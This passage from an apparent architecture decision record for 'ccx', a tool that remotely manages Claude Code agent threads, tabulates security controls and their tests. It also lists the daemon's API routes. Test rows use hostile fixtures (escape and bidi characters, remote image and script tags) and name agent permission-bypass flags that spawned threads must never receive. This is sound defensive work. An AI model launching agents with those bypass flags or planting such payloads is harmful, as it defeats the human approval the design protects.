| C22 [M2] | Control/bidi stripping; literal send-keys | `threads/prompt.ts` | prompt containing `\x1b[2J` and U+202E → stripped; tmux shim sees `-l` or a paste-buffer |
| C23 [M2] | Pairing: 128-bit single-use code, 120s TTL, 5 failures close the window, source ≠ own node, Mac-side confirm | `pairing/*.ts`, CLI `ccx pair` | expired → 410; reuse → 404; 6th bad try → closed; claim from own node/loopback → 403; unconfirmed → no token issued |
| C24 [M2] | `ccx token rotate` / `ccx devices revoke` | CLI + `routes/admin.ts` | revoke → device token 401, push token deleted, audit line |
| C25 [M3] | MCP caps: live threads, children per parent, depth, rate limits | `threads/service.ts` (global), `routes/mcp.ts` | 21st thread → error; 5th child → error; depth 4 → error; 2 spawns within 20s → second denied; each denial audited |
| C26 [M3] | MCP project scoping; never raw paths; no project creation | `routes/mcp.ts` | cross-project without `allowMcpSpawnFrom` → error; path-like project → error |
| C27 [M3] | MCP prompt rules: ≤8 KiB, reject leading `!` `/` `#`, logged in full | `routes/mcp.ts` | each prefix → error; accepted prompt appears in audit |
| C28 [M3] | Spawned threads launched without bypass flags; trust dialogs never auto-accepted | `tmux/launch.ts` | snapshot the launch argv: no `--dangerously-skip-permissions`, `--permission-mode`, `--allowedTools`; no write to `~/.claude.json` (temp HOME check) |
| C29 [M4] | Tauri CSP, no raw HTML, no remote images, minimal capabilities; token not in webview | `apps/desktop/src-tauri/tauri.conf.json`, renderer | Playwright: transcript fixture with `<img src=http://…>` and `<script>` → no network request, no script; grep webview bundle/storage for `ccx_` → none |
| C30 [M5] | iOS Keychain attrs (`AfterFirstUnlockThisDeviceOnly`, not synchronizable, shared access group) | `apps/ios/…/TokenStore.swift` | XCTest reads back the item attributes |
| C31 [M5] | iOS markdown renderer: no HTML/JS, no remote image auto-load | `ChatView` renderer | snapshot test with a malicious fixture; URLProtocol stub records 0 image fetches |
| C32 [M5] | SSH: key-only, host-key pin from QR, hard fail on mismatch | `apps/ios/…/SSH/*` | test against a local sshd fixture with a wrong host key → connection refused, no prompt |
| C33 [M6] | Permission decision: device-only, threadId + digest match, one-shot CAS, 120s expiry, cancelled when the hook connection closes | `routes/permissions.ts`, `permissions/store.ts` | wrong thread/digest → 409; double allow (parallel) → exactly one 200 then 409; after expiry → 410; hook aborts → 410 |
| C34 [M6] | Fail safe: errors/timeouts → no decision → TUI prompt; ccx writes no persistent allow rules | `packages/hooks/permission`, daemon | kill daemon mid-wait → hook prints no decision, exit 0; settings file in temp HOME unchanged after 100 approvals |
| C35 [M6] | Audit entries for request, decision, expiry, cancellation | `audit/log.ts` | e2e: request → allow → 3 lines with matching permissionId; file mode 0600 |
| C36 [M6] | Push payload carries only IDs; Allow shown only after a successful daemon fetch; actions require authentication | daemon `push/apns.ts`, iOS NSE | payload snapshot has no tool/command text; NSE test with fetch failure → category without Allow; action options include `.authenticationRequired` |
| C37 [M6] | APNs key 0600, JWT never logged | `push/apns.ts` | perm check on load; canary (C16) covers the JWT |
| C38 [CI] | Lockfiles frozen, actions pinned by SHA, gitleaks, fixture linter, osv-scanner | `.github/workflows/*` | the workflow itself; a PR that adds an unpinned action or a fixture containing `/Users/realname` must fail |

## 9. API surface this ADR assumes

New or changed routes on top of SPEC §4.7, for `apps/daemon` / `packages/protocol` to adopt or reject in review:
`POST /v1/pairing` (local), `POST /v1/pair/claim` (remote, code-gated), `GET /v1/devices`, `DELETE /v1/devices/:id` (local),
`DELETE /v1/devices/self` (device), `POST /v1/admin/rotate-token` (local), `POST /v1/push/register` (device), `/v1/mcp/*` (local),
`POST /v1/permissions/:id` body `{ threadId, inputDigest, decision }`, and error statuses `401/403/404/409/410/413/421/429/503` as used above.
Files: `$CCX_HOME/token`, `$CCX_HOME/daemon.json`, `$CCX_HOME/audit.jsonl`, `$CCX_HOME/apns/`, `$CCX_HOME/run/daemon.sock` (later).
